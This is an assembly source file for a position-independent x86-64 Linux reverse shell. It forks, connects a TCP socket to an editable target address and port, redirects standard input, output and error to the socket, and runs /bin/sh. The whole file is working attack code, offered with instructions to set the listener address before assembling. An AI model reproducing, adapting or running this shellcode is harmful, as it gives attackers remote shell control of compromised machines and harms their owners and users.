; reverse_shell.asm - Position-independent x86-64 Linux reverse shell
; Edit TARGET_IP and TARGET_PORT below before assembling.
;
; Syscall flow: fork -> socket -> connect -> dup2 x3 -> execve /bin/sh

%define TARGET_IP   0x0100007F   ; 127.0.0.1 in little-endian dword
%define TARGET_PORT 0x901F       ; port 8080 in network byte order

section .text
    global _start

_start:
    jmp get_vars

main:
    ; --- fork: parent exits, child becomes the shell ---
    mov rax, 57
    syscall
    cmp rax, 0
    jne exit                ; parent exits here

    pop rbp                 ; rbp -> sockaddr_in struct (placed after call in get_vars)

    ; --- socket: create AF_INET SOCK_STREAM TCP socket ---
    mov rax, 41
    mov rdi, 2              ; AF_INET
    mov rsi, 1              ; SOCK_STREAM
    mov rdx, 0              ; protocol = 0
    syscall
    cmp rax, 0
    jl  exit                ; exit if socket() failed
    mov rbx, rax            ; save socket fd in rbx (callee-saved; not clobbered by syscalls)

    ; --- connect: connect socket to target listener ---
    mov rax, 42
    mov rdi, rbx
    mov rsi, rbp
    mov rdx, address_len
    syscall
    cmp rax, 0
    jl  exit                ; exit if connect() failed

    ; --- dup2: redirect stdout, stdin, stderr to socket ---
    mov rax, 33
    mov rdi, rbx
    mov rsi, 1
    syscall

    mov rax, 33
    mov rdi, rbx
    mov rsi, 0
    syscall

    mov rax, 33
    mov rdi, rbx
    mov rsi, 2
    syscall

    ; --- execve: exec /bin/sh with socket as I/O ---
    mov rax, 59
    lea rdi, [rbp + 16]     ; /bin/sh string starts 16 bytes after sockaddr_in
    mov rsi, 0              ; argv = NULL
    mov rdx, 0              ; envp = NULL
    syscall

exit:
    mov rax, 60
    mov rdi, 0
    syscall

get_vars:
    call main               ; PIC trampoline: pushes address of address: onto stack
    address:
        dw 2                ; sin_family = AF_INET
        dw TARGET_PORT      ; sin_port (network byte order)
        dd TARGET_IP        ; sin_addr (little-endian dword)
        dq 0                ; sin_zero (padding)

    address_len equ $ - address

    shell db "/bin/sh", 0
